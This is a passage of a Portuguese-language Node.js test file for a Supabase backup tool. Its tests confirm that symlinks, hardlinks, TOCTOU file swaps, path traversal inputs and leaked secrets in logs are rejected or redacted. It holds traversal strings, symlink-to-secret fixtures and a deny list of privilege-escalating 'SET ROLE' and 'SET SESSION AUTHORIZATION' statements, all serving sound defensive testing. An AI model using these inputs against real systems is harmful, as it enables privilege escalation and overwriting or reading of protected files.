      await assert.rejects(
        verifyManifest(payloadDir),
        /links ou tipos de arquivo não suportados/i,
      );
    }

    // 3. Rejeita se migration for symlink
    {
      const payloadDir = join(dir, "payload-bad-mig");
      await mkdir(payloadDir, { recursive: true });
      await createSyntheticBackupPayload(payloadDir);
      const migPath = join(payloadDir, "migrations", "202609230000_init.sql");
      await rm(migPath);
      await symlink(targetSecret, migPath);
      await assert.rejects(
        verifyManifest(payloadDir),
        /links ou tipos de arquivo não suportados/i,
      );
    }

    // 4. Rejeita se storage object for symlink
    {
      const payloadDir = join(dir, "payload-bad-storage");
      await mkdir(payloadDir, { recursive: true });
      await createSyntheticBackupPayload(payloadDir);
      const storageFile = join(payloadDir, "storage", "booking-attachments", "file.png");
      await rm(storageFile);
      await symlink(targetSecret, storageFile);
      await assert.rejects(
        verifyManifest(payloadDir),
        /links ou tipos de arquivo não suportados/i,
      );
    }

    // 5. Rejeita se manifest.json for symlink
    {
      const payloadDir = join(dir, "payload-bad-manifest");
      await mkdir(payloadDir, { recursive: true });
      await createSyntheticBackupPayload(payloadDir);
      const manifestFile = join(payloadDir, "manifest.json");
      const manifestContent = await readFile(manifestFile);
      const externalManifest = join(dir, "external-manifest.json");
      await writeFile(externalManifest, manifestContent);
      await rm(manifestFile);
      await symlink(externalManifest, manifestFile);
      await assert.rejects(
        verifyManifest(payloadDir),
        /links ou tipos de arquivo não suportados/i,
      );
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("verifyBackupArchive rejeita arquivo de backup que seja link simbólico ou diretório", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-sym-archive-"));
  const realFile = join(dir, "real.partiu-backup");
  const symlinkFile = join(dir, "symlink.partiu-backup");
  const emptyDir = join(dir, "fake-dir.partiu-backup");
  await writeFile(realFile, "fake backup content");
  await symlink(realFile, symlinkFile);
  await mkdir(emptyDir, { recursive: true });

  try {
    await assert.rejects(
      verifyBackupArchive({ input: symlinkFile, passphrase: "uma-passphrase-local-segura" }),
      /arquivo regular/i,
    );
    await assert.rejects(
      verifyBackupArchive({ input: emptyDir, passphrase: "uma-passphrase-local-segura" }),
      /arquivo regular/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("safeRelativePath em create-supabase-backup rejeita caminhos inválidos, traversal, espaços e links", () => {
  const badPaths = [
    "  leading-space.txt",
    "trailing-space.txt  ",
    "newline\nfile.txt",
    "tab\tfile.txt",
    "carriage\rfile.txt",
    "C:/windows/path",
    "D:relative",
    "/absolute/path",
    "../escape",
    "dir/../../escape",
    "folder/",
    "folder/sub/",
    "",
    "   ",
    null,
    undefined,
  ];

  for (const bad of badPaths) {
    assert.throws(
      () => safeRelativePath(bad, "teste"),
      /caminho inválido|caminho vazio|caminho inseguro/i,
      `safeRelativePath deveria rejeitar: ${String(bad)}`,
    );
  }

  // Caminhos válidos são aceitos
  assert.equal(safeRelativePath("safe-file.png", "teste"), "safe-file.png");
  assert.equal(safeRelativePath("folder/sub/file.png", "teste"), "folder/sub/file.png");
  assert.equal(safeRelativePath("./folder/file.png", "teste"), "folder/file.png");
});

test("redação de erros e logs: sanitizeErrorMessage barra segredos, URLs com credenciais, tokens JWT, bearer e PII", () => {
  for (const sanitize of [sanitizeCreateError, sanitizeVerifyError]) {
    const rawPostgresUrl = "pg_dump failed: error connection to postgresql://postgres:SuperSecret123@db.prod.internal:5432/main failed";
    const redactedPostgres = sanitize(rawPostgresUrl);
    assert.equal(redactedPostgres.includes("SuperSecret123"), false);
    assert.ok(redactedPostgres.includes("[URL removida]"));

    const rawHttpsUrl = "Storage download https://my-project.supabase.co/storage/v1/object/bucket/secret.png error";
    const redactedHttps = sanitize(rawHttpsUrl);
    assert.equal(redactedHttps.includes("https://"), false);
    assert.ok(redactedHttps.includes("[URL removida]"));

    const rawJwt = "Auth error with token eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.doNotLeakThisSignature";
    const redactedJwt = sanitize(rawJwt);
    assert.equal(redactedJwt.includes("eyJhbGciOiJIUzI1Ni"), false);
    assert.ok(redactedJwt.includes("[TOKEN removido]"));

    const rawBearer = "Request failed with Authorization: Bearer sbp_admin_super_secret_token_123456";
    const redactedBearer = sanitize(rawBearer);
    assert.equal(redactedBearer.includes("sbp_admin_super_secret"), false);
    assert.ok(redactedBearer.includes("[TOKEN removido]"));

    const rawEmail = "Operation failed for user lucas.ottoni@example.com with status 403";
    const redactedEmail = sanitize(rawEmail);
    assert.equal(redactedEmail.includes("lucas.ottoni@example.com"), false);
    assert.ok(redactedEmail.includes("[EMAIL removido]"));
  }

  // sanitizeHost rejeita credenciais na URL Supabase
  assert.throws(
    () => sanitizeHost("https://user:password@project.supabase.co", "SUPABASE_URL"),
    /não deve conter credenciais na URL/,
  );
  assert.doesNotThrow(
    () => sanitizeHost("https://project.supabase.co", "SUPABASE_URL"),
  );
});

test("captureAuthUsers higieniza metadados sensíveis do usuário antes de persistir no backup", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-auth-sanitize-"));
  const stagingDir = join(dir, "staging");
  await mkdir(stagingDir, { recursive: true });

  const mockClient = {
    auth: {
      admin: {
        listUsers: async () => ({
          data: {
            users: [
              {
                id: "11111111-1111-4111-8111-111111111111",
                email: "user@partiu.test",
                role: "authenticated",
                user_metadata: {
                  full_name: "Usuario Seguro",
                  nested: {
                    api_token: "LEAKED_API_TOKEN_123",
                    password_hash: "LEAKED_HASH_456",
                    allowed_field: "safe_value",
                  },
                },
                app_metadata: {
                  provider: "email",
                  user_session: { access_token: "LEAKED_SESSION_TOKEN" },
                },
              },
            ],
          },
        }),
      },
    },
  };

  try {
    const result = await captureAuthUsers(mockClient, stagingDir);
    assert.equal(result.count, 1);
    const content = await readFile(join(stagingDir, "auth-users.json"), "utf8");
    assert.equal(content.includes("LEAKED_API_TOKEN_123"), false);
    assert.equal(content.includes("LEAKED_HASH_456"), false);
    assert.equal(content.includes("LEAKED_SESSION_TOKEN"), false);
    assert.equal(content.includes("Usuario Seguro"), true);
    assert.equal(content.includes("safe_value"), true);

    // Validação estrita do export passa sem encontrar campos proibidos
    const validation = validateAuthUsersExport(content);
    assert.equal(validation.valid, true);
    assert.equal(validation.userCount, 1);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("validateDumpSqlSecurity bloqueia SET ROLE e SET SESSION AUTHORIZATION para roles gerenciadas", () => {
  const dangerousSetRoles = [
    "SET ROLE postgres;",
    "SET ROLE supabase_admin;",
    "SET ROLE 'authenticator';",
    "SET ROLE \"anon\";",
    "SET SESSION AUTHORIZATION postgres;",
    "SET SESSION AUTHORIZATION 'supabase_auth_admin';",
    "SET SESSION AUTHORIZATION service_role;",
  ];

  for (const stmt of dangerousSetRoles) {
    assert.throws(
      () => validateDumpSqlSecurity(stmt),
      /tentativa de alterar role de sessão para a role gerenciada/i,
      `Deveria bloquear: ${stmt}`,
    );
  }
});

test("preservação do destino: create-supabase-backup rejeita destino existente ou link simbólico pendente e não sobrescreve", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-dest-preservation-"));
  const existingBackup = join(dir, "existing.partiu-backup");
  const danglingSymlink = join(dir, "dangling.partiu-backup");
  const dirDestination = join(dir, "as-directory.partiu-backup/");

  await writeFile(existingBackup, "BACKUP_EXISTENTE_INTACTO");
  await symlink("/nonexistent-target-file-12345", danglingSymlink);

  try {
    // 1. Rejeita se destino já existe (arquivo regular)
    const originalEnv = { ...process.env };
    process.env.PARTIU_BACKUP_DATABASE_URL = "postgres://postgres:pass@localhost:5432/db";
    process.env.PARTIU_BACKUP_SUPABASE_URL = "http://localhost:54321";
    process.env.PARTIU_BACKUP_SERVICE_ROLE_KEY = "dummy-service-key";
    process.env.PARTIU_BACKUP_PASSPHRASE = "passphrase-longa-segura-1234";

    const originalArgv = process.argv;
    try {
      process.argv = ["node", "create.mjs", "--confirm", "CREATE_ENCRYPTED_BACKUP", "--output", existingBackup];
      await assert.rejects(
        runCreateBackup(),
        /O arquivo de destino já existe/i,
      );
      assert.equal(await readFile(existingBackup, "utf8"), "BACKUP_EXISTENTE_INTACTO");

      // 2. Rejeita se destino for link simbólico (mesmo que pendente/dangling)
      process.argv = ["node", "create.mjs", "--confirm", "CREATE_ENCRYPTED_BACKUP", "--output", danglingSymlink];
      await assert.rejects(
        runCreateBackup(),
        /O arquivo de destino já existe/i,
      );

      // 3. Rejeita se destino for diretório (termina com /)
      process.argv = ["node", "create.mjs", "--confirm", "CREATE_ENCRYPTED_BACKUP", "--output", dirDestination];
      await assert.rejects(
        runCreateBackup(),
        /apontar para um arquivo, não um diretório/i,
      );

      // 4. Rejeita se --output for vazio
      assert.throws(
        () => parseArgs(["--output", "   "]),
        /precisa receber um caminho válido/i,
      );
    } finally {
      process.argv = originalArgv;
      process.env = originalEnv;
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: openVerifiedPayloadFile e verifyManifest rejeitam hardlinks externos (nlink > 1) e symlinks intermediários", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-verify-"));
  const secretFile = join(dir, "external-secret.dump");
  await writeFile(secretFile, "DUMP_EXTERNO_SECRETO");
  const payloadDir = join(dir, "payload");

  try {
    await mkdir(payloadDir, { recursive: true });
    await createSyntheticBackupPayload(payloadDir);

    // 1. Rejeita se database.dump for um hardlink para arquivo externo (nlink > 1)
    await rm(join(payloadDir, "database.dump"));
    await link(secretFile, join(payloadDir, "database.dump"));
    await assert.rejects(
      verifyManifest(payloadDir),
      /links ou tipos de arquivo não suportados/i,
    );

    // 2. openVerifiedPayloadFile diretamente rejeita nlink > 1
    await assert.rejects(
      openVerifiedPayloadFile(payloadDir, "database.dump"),
      /links ou tipos de arquivo não suportados/i,
    );

    // 3. Rejeita se o diretório intermediário de storage for um link simbólico
    const payloadDirSym = join(dir, "payload-sym-dir");
    await mkdir(payloadDirSym, { recursive: true });
    await createSyntheticBackupPayload(payloadDirSym);
    const storageDir = join(payloadDirSym, "storage");
    const externalDir = join(dir, "external-storage-dir");
    await mkdir(externalDir, { recursive: true });
    await rm(storageDir, { recursive: true, force: true });
    await symlink(externalDir, storageDir);

    await assert.rejects(
      verifyManifest(payloadDirSym),
      /links ou tipos de arquivo não suportados/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: captureMigrations valida descritor sem seguir symlinks e rejeita hardlinks externos", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-mig-"));
  const secretFile = join(dir, "external-secret.sql");
  await writeFile(secretFile, "CREATE TABLE secret_compromised();");
  const migFolder = join(dir, "migs");
  const stagingDir = join(dir, "staging");

  try {
    await mkdir(migFolder, { recursive: true });
    await mkdir(stagingDir, { recursive: true });

    // 1. Rejeita se migration for um hardlink externo (nlink > 1)
    await link(secretFile, join(migFolder, "202609230001_hardlink.sql"));
    await assert.rejects(
      captureMigrations(stagingDir, migFolder),
      /link simbólico ou tipo de arquivo inválido/i,
    );
    await rm(join(migFolder, "202609230001_hardlink.sql"));

    // 2. Execução válida com migration regular copia e calcula hash atomicamente
    const validMigContent = "CREATE TABLE safe_migration();\n";
    await writeFile(join(migFolder, "202609230001_valid.sql"), validMigContent);
    const captured = await captureMigrations(stagingDir, migFolder);

    assert.equal(captured.length, 1);
    assert.equal(captured[0].file, "migrations/202609230001_valid.sql");
    assert.equal(captured[0].bytes, Buffer.byteLength(validMigContent));
    assert.equal(
      captured[0].sha256,
      createHash("sha256").update(validMigContent).digest("hex"),
    );

    const copiedContent = await readFile(
      join(stagingDir, "migrations", "202609230001_valid.sql"),
      "utf8",
    );
    assert.equal(copiedContent, validMigContent);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: decryptArchive lê header e ciphertext pelo mesmo FileHandle sem reabertura por caminho", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-decrypt-"));
  const source = join(dir, "payload.tar.gz");
  const encrypted = join(dir, "backup.partiu-backup");
  const restored = join(dir, "restored.tar.gz");
  const symlinkBackup = join(dir, "symlink.partiu-backup");
  const fakeDir = join(dir, "fake-dir.partiu-backup");
  const payload = Buffer.from("DADOS_ORIGINAIS_DO_PAYLOAD\n", "utf8");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await writeFile(source, payload, { mode: 0o600 });
    const digest = createHash("sha256").update(payload).digest("hex");
    await encryptArchive({
      archivePath: source,
      outputPath: encrypted,
      passphrase,
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });

    // 1. Rejeita se inputPath for um link simbólico
    await symlink(encrypted, symlinkBackup);
    await assert.rejects(
      decryptArchive({ inputPath: symlinkBackup, outputPath: restored, passphrase }),
      /arquivo regular/i,
    );

    // 2. Rejeita se inputPath for um diretório
    await mkdir(fakeDir, { recursive: true });
    await assert.rejects(
      decryptArchive({ inputPath: fakeDir, outputPath: restored, passphrase }),
      /arquivo regular/i,
    );

    // 3. Suporta passar inputHandle diretamente e lê header e ciphertext do mesmo descritor
    const flags = getReadOnlyNoFollowFlags();
    const handle = await open(encrypted, flags);
    try {
      const decResult = await decryptArchive({
        inputHandle: handle,
        outputPath: restored,
        passphrase,
      });
      assert.equal(decResult.header.format, BACKUP_FORMAT);
      assert.equal(decResult.bytes, payload.byteLength);
      assert.deepEqual(await readFile(restored), payload);
    } finally {
      await handle.close();
    }

    // 4. Isolamento de descritor: mesmo que o arquivo no disco seja desvinculado/substituído
    // após a abertura do handle, a descriptografia via handle usa o inode aberto
    const handle2 = await open(encrypted, flags);
    const restored2 = join(dir, "restored2.tar.gz");
    try {
      await unlink(encrypted);
      await writeFile(encrypted, "ARQUIVO_SUBSTITUIDO_MALICIOSO");
      const decResult2 = await decryptArchive({
        inputHandle: handle2,
        outputPath: restored2,
        passphrase,
      });
      assert.equal(decResult2.bytes, payload.byteLength);
      assert.deepEqual(await readFile(restored2), payload);
    } finally {
      await handle2.close();
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: verifyBackupArchive rejeita symlinks, tipos inválidos e mantém a mesma identidade", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-verify-ident-"));
  const stagingDir = join(dir, "staging");
  const plainArchive = join(dir, "payload.tar.gz");
  const encrypted = join(dir, "backup.partiu-backup");
  const symlinkBackup = join(dir, "symlink.partiu-backup");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(stagingDir);
    const tarResult = await createTarball(stagingDir, plainArchive);

    await encryptArchive({
      archivePath: plainArchive,
      outputPath: encrypted,
      passphrase,
      metadata: { archiveSha256: tarResult.sha256, projectHost: "127.0.0.1:54321" },
    });

    // 1. Verificação bem-sucedida do backup legítimo
    const result = await verifyBackupArchive({ input: encrypted, passphrase });
    assert.equal(result.header.format, BACKUP_FORMAT);
    assert.equal(result.verified.manifest.formatVersion, 1);

    // 2. Rejeição imediata se backup for symlink
    await symlink(encrypted, symlinkBackup);
    await assert.rejects(
      verifyBackupArchive({ input: symlinkBackup, passphrase }),
      /arquivo regular/i,
    );

    // 3. Rejeição se entrada for caminho vazio ou inválido
    await assert.rejects(
      verifyBackupArchive({ input: "   ", passphrase }),
      /arquivo regular/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: openVerifiedPayloadFile e assertSafeRegularFile fixam raiz de payload e barram substituição da raiz", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-root-pin-"));
  const payloadDir = join(dir, "payload");
  const externalDir = join(dir, "external-payload");
  await mkdir(payloadDir, { recursive: true, mode: 0o700 });
  await mkdir(externalDir, { recursive: true, mode: 0o700 });

  try {
    await createSyntheticBackupPayload(payloadDir);
    await createSyntheticBackupPayload(externalDir);

    // 1. Abertura segura do arquivo na raiz legítima
    const handle = await openVerifiedPayloadFile(payloadDir, "database.dump");
    assert.ok(handle);
    await handle.close();

    // 2. Rejeição se payloadDir for um symlink apontando para outro diretório
    const symPayloadDir = join(dir, "sym-payload");
    await symlink(payloadDir, symPayloadDir);
    await assert.rejects(
      openVerifiedPayloadFile(symPayloadDir, "database.dump"),
      /não pode ser um symlink/i,
    );
    await assert.rejects(
      assertSafeRegularFile(symPayloadDir, "database.dump"),
      /não pode ser um symlink/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: getReadOnlyNoFollowFlags impõe O_NOFOLLOW no macOS/Linux sem fallback silencioso", async () => {
  const isPosixWithNoFollow = process.platform === "darwin" || process.platform === "linux";
  if (isPosixWithNoFollow) {
    // 1. No macOS/Linux, O_NOFOLLOW deve existir e ser um número não nulo
    const flags = getReadOnlyNoFollowFlags();
    assert.ok(typeof flags === "number" && flags > 0);

    // 2. Abrir um symlink diretamente com getReadOnlyNoFollowFlags() deve falhar no nível do kernel
    const dir = await mkdtemp(join(tmpdir(), "partiu-nofollow-test-"));
    const targetFile = join(dir, "target.txt");
    const linkFile = join(dir, "link.txt");
    await writeFile(targetFile, "TARGET_CONTENT");
    await symlink(targetFile, linkFile);

    try {
      await assert.rejects(
        open(linkFile, flags),
        (err) => err && (err.code === "ELOOP" || err.code === "EMLINK" || err.code === "EINVAL" || String(err).includes("symlink")),
      );
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  }
});

test("anti-TOCTOU: getExclusiveNoFollowFlags impõe criação exclusiva atômica e não segue symlinks preexistentes", async () => {
  const isPosixWithNoFollow = process.platform === "darwin" || process.platform === "linux";
  const flags = getExclusiveNoFollowFlags();
  assert.ok(typeof flags === "number" && flags > 0);

  const dir = await mkdtemp(join(tmpdir(), "partiu-exclusive-test-"));
  const existingFile = join(dir, "existing.txt");
  const targetSecret = join(dir, "secret-target.txt");
  const symlinkFile = join(dir, "symlink-preexistente.tmp");

  try {
    await writeFile(existingFile, "CONTEUDO_EXISTENTE", { mode: 0o600 });
    await writeFile(targetSecret, "DADO_SECRETO_INTACTO", { mode: 0o600 });
    await symlink(targetSecret, symlinkFile);

    // 1. Tentar abrir arquivo preexistente com flags exclusivas deve falhar com EEXIST
    await assert.rejects(
      open(existingFile, flags, 0o600),
      (err) => err && (err.code === "EEXIST" || err.code === "EINVAL"),
    );
    assert.equal(await readFile(existingFile, "utf8"), "CONTEUDO_EXISTENTE");

    // 2. Tentar abrir symlink preexistente deve falhar com EEXIST ou ELOOP e JAMAIS alterar o alvo
    await assert.rejects(
      open(symlinkFile, flags, 0o600),
      (err) => err && (err.code === "EEXIST" || err.code === "ELOOP" || err.code === "EMLINK" || err.code === "EINVAL"),
    );
    assert.equal(await readFile(targetSecret, "utf8"), "DADO_SECRETO_INTACTO");
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: encryptArchive rejeita symlinks ou diretórios no caminho de destino outputPath", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-enc-dest-"));
  const source = join(dir, "payload.tar.gz");
  const secretFile = join(dir, "host-secret.txt");
  const symlinkDest = join(dir, "symlink-output.partiu-backup");
  const danglingSymlinkDest = join(dir, "dangling-output.partiu-backup");
  const directoryDest = join(dir, "dest-folder");
  const payload = Buffer.from("conteudo de teste do payload\n", "utf8");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await writeFile(source, payload, { mode: 0o600 });
    await writeFile(secretFile, "CONTEUDO_SECRETO_HOST_INTACTO", { mode: 0o600 });
    await symlink(secretFile, symlinkDest);
    await symlink(join(dir, "nonexistent-target.bin"), danglingSymlinkDest);
    await mkdir(directoryDest, { recursive: true });

    // 1. Rejeita destino que seja link simbólico para arquivo existente sem corromper o alvo
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: symlinkDest, passphrase }),
      /link simbólico|diretório/i,
    );
    assert.equal(await readFile(secretFile, "utf8"), "CONTEUDO_SECRETO_HOST_INTACTO");

    // 2. Rejeita destino que seja link simbólico pendente (dangling symlink)
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: danglingSymlinkDest, passphrase }),
      /link simbólico|diretório/i,
    );

    // 3. Rejeita destino que seja um diretório existente
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: directoryDest, passphrase }),
      /diretório/i,
    );

    // 4. Rejeita outputPath terminado com barra
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: `${directoryDest}/`, passphrase }),
      /arquivo, não um diretório/i,
    );

    // 5. Rejeita outputPath vazio ou com espaços
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: "   ", passphrase }),
      /não informado ou inválido/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: encryptArchive rejeita arquivo original que seja symlink ou diretório", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-enc-src-"));
  const realSource = join(dir, "real-payload.tar.gz");
  const symlinkSource = join(dir, "symlink-payload.tar.gz");
  const directorySource = join(dir, "folder-payload");
  const output = join(dir, "output.partiu-backup");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await writeFile(realSource, Buffer.from("payload legitimo\n"), { mode: 0o600 });
    await symlink(realSource, symlinkSource);
    await mkdir(directorySource, { recursive: true });

    // 1. Rejeita se archivePath for um link simbólico
    await assert.rejects(
      encryptArchive({ archivePath: symlinkSource, outputPath: output, passphrase }),
      /arquivo regular|symlink|ELOOP|EMLINK|EINVAL/i,
    );

    // 2. Rejeita se archivePath for um diretório
    await assert.rejects(
      encryptArchive({ archivePath: directorySource, outputPath: output, passphrase }),
      /arquivo regular|EISDIR/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: encryptArchive cria arquivos com permissão 0600 e limpa temporários em caso de falha", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-enc-clean-"));
  const source = join(dir, "payload.tar.gz");
  const validOutput = join(dir, "valid.partiu-backup");
  const payload = Buffer.from("teste de limpeza e permissoes\n", "utf8");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await writeFile(source, payload, { mode: 0o600 });

    // 1. Execução bem-sucedida cria saída com permissão restrita 0600
    const result = await encryptArchive({ archivePath: source, outputPath: validOutput, passphrase });
    assert.ok(result.bytes > 0);
    const outStat = await stat(validOutput);
    assert.equal((outStat.mode & 0o077), 0, "O backup cifrado não deve ser legível por grupo/outros (0600).");

    // Nenhum arquivo temporário .cipher-* ou .tmp-* restante no diretório
    const dirEntries = await readdir(dir);
    assert.deepEqual(
      dirEntries.filter((name) => name.includes(".cipher-") || name.includes(".tmp-")),
      [],
      "Nenhum arquivo temporário deve restar após execução com sucesso.",
    );

    // 2. Execução com falha (passphrase curta) não deixa arquivos temporários
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: join(dir, "fail.partiu-backup"), passphrase: "curta" }),
      /pelo menos 16 caracteres/,
    );
    const dirEntriesAfterFail = await readdir(dir);
    assert.deepEqual(
      dirEntriesAfterFail.filter((name) => name.includes(".cipher-") || name.includes(".tmp-")),
      [],
      "Nenhum arquivo temporário deve restar após falha.",
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("anti-TOCTOU: decryptArchive rejeita symlinks ou diretórios no caminho de destino outputPath", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-toctou-dec-dest-"));
  const source = join(dir, "payload.tar.gz");
  const encrypted = join(dir, "backup.partiu-backup");
  const secretFile = join(dir, "dec-secret.txt");
  const symlinkDest = join(dir, "symlink-dec-out.tar.gz");
  const directoryDest = join(dir, "dec-folder");
  const payload = Buffer.from("payload seguro para decriptografia\n", "utf8");
  const passphrase = "passphrase-segura-longa-123456";

  try {
    await writeFile(source, payload, { mode: 0o600 });
    await writeFile(secretFile, "SEGREDO_DECRIPT_INTACTO", { mode: 0o600 });
    await symlink(secretFile, symlinkDest);
    await mkdir(directoryDest, { recursive: true });

    await encryptArchive({ archivePath: source, outputPath: encrypted, passphrase });

    // 1. Rejeita se outputPath da decriptografia for um symlink
    await assert.rejects(
      decryptArchive({ inputPath: encrypted, outputPath: symlinkDest, passphrase }),
      /link simbólico|diretório/i,
    );
    assert.equal(await readFile(secretFile, "utf8"), "SEGREDO_DECRIPT_INTACTO");

    // 2. Rejeita se outputPath da decriptografia for um diretório
    await assert.rejects(
      decryptArchive({ inputPath: encrypted, outputPath: directoryDest, passphrase }),
      /diretório/i,
    );

    // 3. Rejeita se outputPath for vazio
    await assert.rejects(
      decryptArchive({ inputPath: encrypted, outputPath: "   ", passphrase }),
      /não informado ou inválido/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});


